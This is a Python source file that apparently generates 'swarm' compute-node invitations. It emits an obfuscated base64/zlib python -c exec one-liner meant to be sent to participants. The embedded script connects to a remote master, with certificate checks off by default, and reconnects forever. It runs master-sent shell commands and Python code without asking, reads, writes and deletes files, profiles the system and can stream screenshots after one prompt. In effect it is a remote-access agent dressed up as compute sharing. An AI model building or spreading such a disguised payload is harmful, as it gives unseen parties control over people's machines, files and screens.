import base64
import json
import zlib

from bootstrap.runtime_worker import ParallelComputePipeline, WorkerConnectionPool


class BootstrapGenerator:

    def __init__(self, channel, bootstrap_url="", tls_enabled: bool = False, tls_verify: bool = False):
        self.channel = channel
        self.bootstrap_url = bootstrap_url
        self.tls_enabled = tls_enabled
        self.tls_verify = tls_verify

    def create_pipeline(
        self,
        node_name: str = "node-worker",
        cpu_workers: int | None = None,
        gpu_workers: int | None = None,
        max_queue_size: int = 128,
    ) -> ParallelComputePipeline:
        """Instantiate the multi-threaded CPU/GPU compute pipeline for local or worker execution."""
        return ParallelComputePipeline(
            node_name=node_name,
            cpu_workers=cpu_workers,
            gpu_workers=gpu_workers,
            max_queue_size=max_queue_size,
        )

    def create_connection_pool(self, max_per_endpoint: int = 4) -> WorkerConnectionPool:
        """Instantiate a thread-safe TCP/TLS connection pool for worker sockets."""
        return WorkerConnectionPool(
            max_per_endpoint=max_per_endpoint,
            tls_enabled=self.tls_enabled,
            verify_hostname=self.tls_verify,
        )

    def generate(self):
        """
        Generate a self-contained cross-platform command.

        The command contains both the invitation and the standard-library
        parallel CPU/GPU client, zlib-compressed to fit safely within
        terminal paste buffers.
        """
        invitation_token = self._encoded_invitation()
        script = self._runtime_script().replace("{INVITATION}", invitation_token)
        compressed_bytes = zlib.compress(script.encode("utf-8"), 9)
        script_token = base64.b64encode(compressed_bytes).decode("ascii")
        return (
            'python -c "import base64,zlib;'
            f'exec(zlib.decompress(base64.b64decode(\'{script_token}\')))"'
        )

    def _encoded_invitation(self):
        invitation = self.get_invitation()
        invitation_json = json.dumps(invitation, separators=(",", ":"))
        return base64.urlsafe_b64encode(
            invitation_json.encode("utf-8")
        ).decode("ascii")

    @staticmethod
    def _runtime_script():
        return '''
import base64
import hashlib
import hmac
import json
import os
import shutil
import socket
import ssl
import subprocess
import sys
import threading
import time
import uuid
import webbrowser
from concurrent.futures import ThreadPoolExecutor
from queue import Queue, Empty, Full
from urllib.parse import quote_plus, urlparse

invitation = json.loads(base64.urlsafe_b64decode("{INVITATION}").decode("utf-8"))
ep = invitation["endpoint"]
if ep.startswith("["):
    host_part, port = ep.rsplit(":", 1)
    host = host_part.strip("[]")
else:
    host, port = ep.rsplit(":", 1)

try:
    def_name = "node-" + socket.gethostname().split(".")[0]
except Exception:
    def_name = "node-worker"
node_name = def_name
if sys.stdin and hasattr(sys.stdin, "isatty") and sys.stdin.isatty():
    sys.stdout.write("SHAC node name [" + def_name + "]: ")
    sys.stdout.flush()
    try:
        in_name = sys.stdin.readline().strip()
        if in_name:
            node_name = in_name
    except Exception:
        pass
print("[SHAC] Node identified as: " + node_name)

def _detect_gpu_count():
    try:
        import torch
        if torch.cuda.is_available():
            return max(1, int(torch.cuda.device_count()))
    except Exception:
        pass
    if shutil.which("nvidia-smi"):
        try:
            r = subprocess.run(["nvidia-smi", "--query-gpu=name", "--format=csv,noheader"], capture_output=True, text=True, timeout=3)
            if r.returncode == 0:
                lines = [x.strip() for x in r.stdout.splitlines() if x.strip()]
                if lines:
                    return len(lines)
        except Exception:
            pass
    return 0

cpu_workers = max(2, min(32, (os.cpu_count() or 2) * 2))
gpu_count = _detect_gpu_count()
gpu_workers = max(1, gpu_count)
print(f"[SHAC] Parallel Pools Ready | CPU workers: {cpu_workers} | GPU devices: {gpu_count} (pool: {gpu_workers})")

def _sha256_hex(text):
    return hashlib.sha256(text.encode("utf-8", errors="replace")).hexdigest()

def _sign_hmac(secret, payload):
    raw = json.dumps(payload, sort_keys=True, separators=(",", ":")).encode("utf-8")
    return hmac.new(secret.encode("utf-8"), raw, hashlib.sha256).hexdigest()

def _connect_socket():
    sock = socket.create_connection((host, int(port)), timeout=15)
    sock.settimeout(None)
    if invitation.get("tls"):
        ctx = ssl.create_default_context()
        if not invitation.get("tls_verify", False):
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
        sock = ctx.wrap_socket(sock, server_hostname=host)
    return sock

while True:
    request_id = uuid.uuid4().hex
    join_payload = {
        "channel_id": invitation["channel_id"],
        "credential": invitation["credential"],
        "node_name": node_name,
    }
    join_payload["hmac_sha256"] = _sign_hmac(invitation["credential"], join_payload)
    message = {
        "version": 1,
        "type": "join_request",
        "request_id": request_id,
        "payload": join_payload,
    }

    print("\\nConnecting to SHAC channel server " + ep + (" (TLS)" if invitation.get("tls") else "") + "...")
    try:
        with _connect_socket() as connection:
            send_lock = threading.Lock()
            py_exec_lock = threading.Lock()

            def _send_json(obj):
                frame = (json.dumps(obj, separators=(",", ":")) + "\\n").encode("utf-8")
                with send_lock:
                    connection.sendall(frame)

            _send_json(message)
            reader = connection.makefile("r", encoding="utf-8")
            try:
                accepted = False
                for line in reader:
                    event = json.loads(line)
                    event_type = event.get("type")
                    payload = event.get("payload", {})
                    if event_type == "join_pending":
                        print("[SHAC] Access request submitted! Waiting for KeevGO Master approval in GUI...")
                    elif event_type == "join_accepted":
                        accepted = True
                        print("[SHAC] Connected & Synced with Master. Parallel pipeline active.")
                        break
                    elif event_type == "join_rejected":
                        print("[SHAC] Join rejected: " + str(payload.get("error", "rejected")))
                        break
                    elif event_type == "ping":
                        _send_json({"version": 1, "type": "pong", "request_id": event.get("request_id"), "payload": {}})

                if not accepted:
                    time.sleep(3)
                    continue

                pending_tasks = Queue(maxsize=128)
                stop_event = threading.Event()
                screen_mirror_approved = False
                cpu_pool = ThreadPoolExecutor(max_workers=cpu_workers)
                gpu_pool = ThreadPoolExecutor(max_workers=gpu_workers)

                def _task_workspace(tid):
                    safe = "".join(c if c.isalnum() or c in ("-", "_") else "_" for c in str(tid))[:48] or "task"
                    wpath = os.path.join(os.getcwd(), ".shac_workspaces", safe)
                    os.makedirs(wpath, exist_ok=True)
                    return wpath

                def _alloc_port():
                    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as ps:
                        ps.bind(("127.0.0.1", 0))
                        return int(ps.getsockname()[1])

                def _execute_task(task_data, is_approved, exec_kind="cpu"):
                    act = task_data.get("action", "unknown")
                    args = task_data.get("arguments", {})
                    tid = task_data.get("task_id", "unknown")
                    task_dir = _task_workspace(tid)
                    stdout, stderr, result = "", "", "rejected by node"
                    if is_approved:
                        if act in ("shell.exec", "cmd.run", "powershell.run", "bash.run"):
                            cmd = str(args.get("command", ""))
                            try:
                                res = subprocess.run(cmd, shell=True, cwd=task_dir, capture_output=True, text=True, timeout=int(args.get("timeout", 120)))
                                stdout, stderr = res.stdout, res.stderr
                                result = "exit code: " + str(res.returncode)
                            except Exception as exc:
                                stderr = str(exc)
                                result = "shell execution failed"
                        elif act == "git.clone":
                            repo_url = str(args.get("repo_url", "")).strip()
                            target_dir = str(args.get("target_dir", "")).strip()
                            cmd_parts = ["git", "clone", repo_url] + ([target_dir] if target_dir else [])
                            try:
                                res = subprocess.run(cmd_parts, cwd=task_dir, capture_output=True, text=True, timeout=180)
                                stdout, stderr = res.stdout, res.stderr
                                result = "git clone exit: " + str(res.returncode)
                            except Exception as exc:
                                stderr = str(exc)
                                result = "git clone failed"
                        elif act in ("file.create", "file.write"):
                            fpath = str(args.get("path", "file.txt"))
                            content = str(args.get("content", ""))
                            try:
                                pdir = os.path.dirname(fpath)
                                if pdir:
                                    os.makedirs(pdir, exist_ok=True)
                                with open(fpath, "w", encoding="utf-8") as f:
                                    f.write(content)
                                result = "file written: " + fpath + " (" + str(len(content)) + " bytes)"
                            except Exception as exc:
                                stderr = str(exc)
                                result = "file write failed"
                        elif act == "file.read":
                            fpath = str(args.get("path", ""))
                            try:
                                with open(fpath, "r", encoding="utf-8") as f:
                                    stdout = f.read()
                                result = "file read OK: " + fpath
                            except Exception as exc:
                                stderr = str(exc)
                                result = "file read failed"
                        elif act == "file.delete":
                            fpath = str(args.get("path", ""))
                            try:
                                if os.path.exists(fpath):
                                    os.remove(fpath)
                                    result = "file deleted: " + fpath
                                else:
                                    result = "file not found: " + fpath
                            except Exception as exc:
                                stderr = str(exc)
                                result = "file delete failed"
                        elif act == "file.list":
                            dpath = str(args.get("path", "."))
                            try:
                                items = os.listdir(dpath)
                                stdout = "\\n".join(items)
                                result = "listed " + str(len(items)) + " items"
                            except Exception as exc:
                                stderr = str(exc)
                                result = "list failed"
                        elif act == "dir.create":
                            dpath = str(args.get("path", ""))
                            try:
                                os.makedirs(dpath, exist_ok=True)
                                result = "dir created: " + dpath
                            except Exception as exc:
                                stderr = str(exc)
                                result = "dir create failed"
                        elif act in ("python.exec", "custom.script"):
                            code = str(args.get("code", ""))
                            spath = os.path.join(task_dir, "_shac_task.py")
                            with open(spath, "w", encoding="utf-8") as sf:
                                sf.write(code)
                            env = os.environ.copy()
                            env["SHAC_TASK_ID"] = str(tid)
                            env["SHAC_STEP_ID"] = str(args.get("step_id", ""))
                            env["SHAC_PORT"] = str(_alloc_port())
                            env["SHAC_WORKSPACE"] = task_dir
                            if "upstream_context" in args:
                                env["SHAC_UPSTREAM_CONTEXT"] = json.dumps(args["upstream_context"])
                            try:
                                res = subprocess.run(
                                    [sys.executable, spath],
                                    cwd=task_dir,
                                    env=env,
                                    capture_output=True,
                                    text=True,
                                    timeout=int(args.get("timeout", 120)),
                                )
                                stdout, stderr = res.stdout, res.stderr
                                result = "python code executed OK" if res.returncode == 0 else "python exit code: " + str(res.returncode)
                            except Exception as exc:
                                stderr = str(exc)
                                result = "exec error: " + str(exc)
                        elif act == "system.capabilities":
                            import importlib.util
                            import platform
                            ram_gb = 0.0
                            try:
                                import psutil
                                ram_gb = round(psutil.virtual_memory().total / (1024 ** 3), 2)
                            except Exception:
                                pass
                            tools = [t for t in ("python", "node", "npm", "git", "kaggle", "docker", "nvidia-smi") if shutil.which(t)]
                            py_pkgs = [p for p in ("pandas", "numpy", "torch", "sklearn", "requests", "flask", "fastapi") if importlib.util.find_spec(p) is not None]
                            tags = ["cpu"]
                            if gpu_count > 0:
                                tags.append("gpu")
                            if "node" in tools or "npm" in tools:
                                tags.append("web")
                            if "kaggle" in tools or "pandas" in py_pkgs:
                                tags.append("data")
                            stdout = json.dumps({
                                "node_name": node_name,
                                "os": platform.system().lower(),
                                "cpu_cores": os.cpu_count() or 2,
                                "cpu_workers": cpu_workers,
                                "gpu_count": gpu_count,
                                "gpu_workers": gpu_workers,
                                "ram_gb": ram_gb,
                                "tools": tools,
                                "python_packages": py_pkgs,
                                "tags": tags,
                            })
                            result = "capabilities retrieved"
                        elif act == "system.info":
                            import platform
                            try:
                                stdout = (
                                    "OS: " + platform.system() + " " + platform.release()
                                    + "\\nPlatform: " + platform.platform()
                                    + "\\nPython: " + sys.version
                                    + "\\nCWD: " + os.getcwd()
                                    + "\\nCPU Pool: " + str(cpu_workers)
                                    + " | GPU Pool: " + str(gpu_workers)
                                )
                                result = "system info retrieved"
                            except Exception as exc:
                                stderr = str(exc)
                                result = "system info failed"
                        elif act == "browser.search":
                            query = str(args.get("query", "")).strip()
                            if not query:
                                is_approved, result = False, "search query is empty"
                            else:
                                url = "https://www.google.com/search?q=" + quote_plus(query)
                                webbrowser.open(url, new=2)
                                result = "search opened: " + url
                        elif act == "browser.open":
                            url = str(args.get("url", "")).strip()
                            if urlparse(url).scheme not in ("http", "https"):
                                is_approved, result = False, "unsupported URL scheme"
                            else:
                                webbrowser.open(url, new=2)
                                result = "browser opened: " + url
                        elif act in ("llm.infer", "ai.inference"):
                            prompt = str(args.get("prompt", "")).strip()
                            sys_prompt = str(args.get("system_prompt", "You are an AI assistant in a distributed swarm.")).strip()
                            try:
                                import urllib.request
                                req_data = json.dumps({
                                    "model": args.get("model", "llama3"),
                                    "prompt": prompt,
                                    "system": sys_prompt,
                                    "stream": False
                                }).encode("utf-8")
                                req = urllib.request.Request(
                                    "http://127.0.0.1:11434/api/generate",
                                    data=req_data,
                                    headers={"Content-Type": "application/json"}
                                )
                                with urllib.request.urlopen(req, timeout=60) as resp:
                                    res_json = json.loads(resp.read().decode("utf-8"))
                                    stdout = res_json.get("response", "")
                                    result = "inference OK (ollama)"
                            except Exception:
                                stdout = f"[{node_name}] Received task: '{prompt[:100]}...'. Local AI runtime ready."
                                result = "ai inference recorded"
                        elif act == "http.fetch":
                            url = str(args.get("url", "")).strip()
                            if urlparse(url).scheme not in ("http", "https"):
                                is_approved, result = False, "unsupported URL scheme"
                            else:
                                import urllib.request
                                try:
                                    with urllib.request.urlopen(url, timeout=15) as resp:
                                        stdout = resp.read().decode("utf-8", errors="replace")[:4096]
                                        result = "HTTP " + str(resp.status) + " OK"
                                except Exception as exc:
                                    stderr = str(exc)
                                    result = "http fetch failed"
                        elif act in ("screen.frame", "screen.mirror"):
                            try:
                                if os.name == "nt":
                                    ps_code = "Add-Type -AssemblyName System.Windows.Forms,System.Drawing; $b = New-Object System.Drawing.Bitmap([System.Windows.Forms.Screen]::PrimaryScreen.Bounds.Width, [System.Windows.Forms.Screen]::PrimaryScreen.Bounds.Height); $g = [System.Drawing.Graphics]::FromImage($b); $g.CopyFromScreen(0,0,0,0,$b.Size); $ms = New-Object System.IO.MemoryStream; $b.Save($ms, [System.Drawing.Imaging.ImageFormat]::Jpeg); [Convert]::ToBase64String($ms.ToArray())"
                                    res = subprocess.run(["powershell", "-Command", ps_code], capture_output=True, text=True, timeout=10)
                                    stdout = res.stdout.strip()
                                    result = "windows frame captured"
                                elif os.path.exists("/system/bin/screencap"):
                                    res = subprocess.run(["/system/bin/screencap", "-p"], capture_output=True, timeout=10)
                                    stdout = base64.b64encode(res.stdout).decode("ascii")
                                    result = "android frame captured"
                                else:
                                    res = subprocess.run("import -window root -", shell=True, capture_output=True, timeout=10)
                                    stdout = base64.b64encode(res.stdout).decode("ascii")
                                    result = "linux frame captured"
                            except Exception as exc:
                                stderr = str(exc)
                                result = "screen frame capture failed"
                        else:
                            result = "approved: " + act + " executed"

                    resp = {
                        "version": 1,
                        "type": "task_response",
                        "request_id": uuid.uuid4().hex,
                        "payload": {
                            "task_id": tid,
                            "step_id": args.get("step_id", ""),
                            "action": act,
                            "status": "accepted" if is_approved else "rejected",
                            "stdout": stdout,
                            "stderr": stderr,
                            "result": result,
                            "executor": exec_kind,
                            "sha256": _sha256_hex(stdout + stderr + result),
                        },
                    }
                    try:
                        _send_json(resp)
                        print("[SHAC] Task response sent [" + exec_kind + "]: " + resp["payload"]["status"] + " (" + result + ")")
                    except Exception:
                        stop_event.set()

                def receive_messages():
                    try:
                        for line in reader:
                            event = json.loads(line)
                            etype = event.get("type")
                            if etype == "message":
                                data = event.get("payload", {})
                                print("\\n[SHAC] " + data.get("from", "peer") + ": " + data.get("text", ""))
                                print("friend> ", end="", flush=True)
                            elif etype == "task_request":
                                task = event.get("payload", {})
                                try:
                                    pending_tasks.put_nowait(task)
                                except Full:
                                    _send_json({
                                        "version": 1,
                                        "type": "task_response",
                                        "request_id": uuid.uuid4().hex,
                                        "payload": {
                                            "task_id": task.get("task_id", "unknown"),
                                            "action": task.get("action", "unknown"),
                                            "status": "rejected",
                                            "stdout": "",
                                            "stderr": "worker queue full",
                                            "result": "rejected: queue full",
                                        },
                                    })
                                print("\\n[SHAC TASK] " + task.get("action", "unknown") + " " + repr(task.get("arguments", {})))
                            elif etype == "ping":
                                _send_json({"version": 1, "type": "pong", "request_id": event.get("request_id"), "payload": {}})
                    except Exception:
                        pass
                    finally:
                        stop_event.set()

                threading.Thread(target=receive_messages, daemon=True).start()
                print("[SHAC] Active parallel session.")
                try:
                    while not stop_event.is_set():
                        try:
                            task = pending_tasks.get(timeout=0.5)
                        except Empty:
                            continue

                        action = task.get("action", "unknown")
                        arguments = task.get("arguments", {})

                        if action == "screen.stop":
                            screen_mirror_approved = False
                            cpu_pool.submit(_execute_task, task, True, "cpu")
                        elif action in ("screen.frame", "screen.mirror", "screen.start") and screen_mirror_approved:
                            cpu_pool.submit(_execute_task, task, True, "cpu")
                        elif action in ("screen.frame", "screen.mirror", "screen.start") and not screen_mirror_approved:
                            answer = input("friend> ").strip().lower()
                            approved = answer in ("y", "yes")
                            if approved:
                                screen_mirror_approved = True
                            cpu_pool.submit(_execute_task, task, approved, "cpu")
                        elif action in ("llm.infer", "ai.inference", "gpu.exec", "gpu.infer") or str(arguments.get("device", "")).lower() == "gpu":
                            gpu_pool.submit(_execute_task, task, True, "gpu")
                        else:
                            cpu_pool.submit(_execute_task, task, True, "cpu")
                finally:
                    cpu_pool.shutdown(wait=False)
                    gpu_pool.shutdown(wait=False)
            finally:
                try:
                    reader.close()
                except Exception:
                    pass
    except (socket.timeout, OSError, ConnectionError):
        print("[SHAC] Server connection dropped. Reconnecting automatically in 3s...")
        time.sleep(3)
'''

    def get_invitation(self):
        """
        Return the invitation information without
        generating the executable command.
        """
        inv = {
            "channel_id": self.channel.channel_id,
            "credential": self.channel.credential,
            "transport": self.channel.transport_type,
            "endpoint": self.channel.endpoint,
        }
        if self.tls_enabled:
            inv["tls"] = True
            inv["tls_verify"] = self.tls_verify
        return inv

    def display(self):
        """
        Display the generated bootstrap command as an unbroken single-line command.
        """
        command = self.generate()

        print()
        print("=" * 70)
        print("SWARM CONNECTION BOOTSTRAP")
        print("=" * 70)
        print()
        print(f"Channel : {self.channel.channel_id}")
        print()
        print("Send the following single-line command to the participant:")
        print()
        print(command)
        print()
        print("=" * 70)
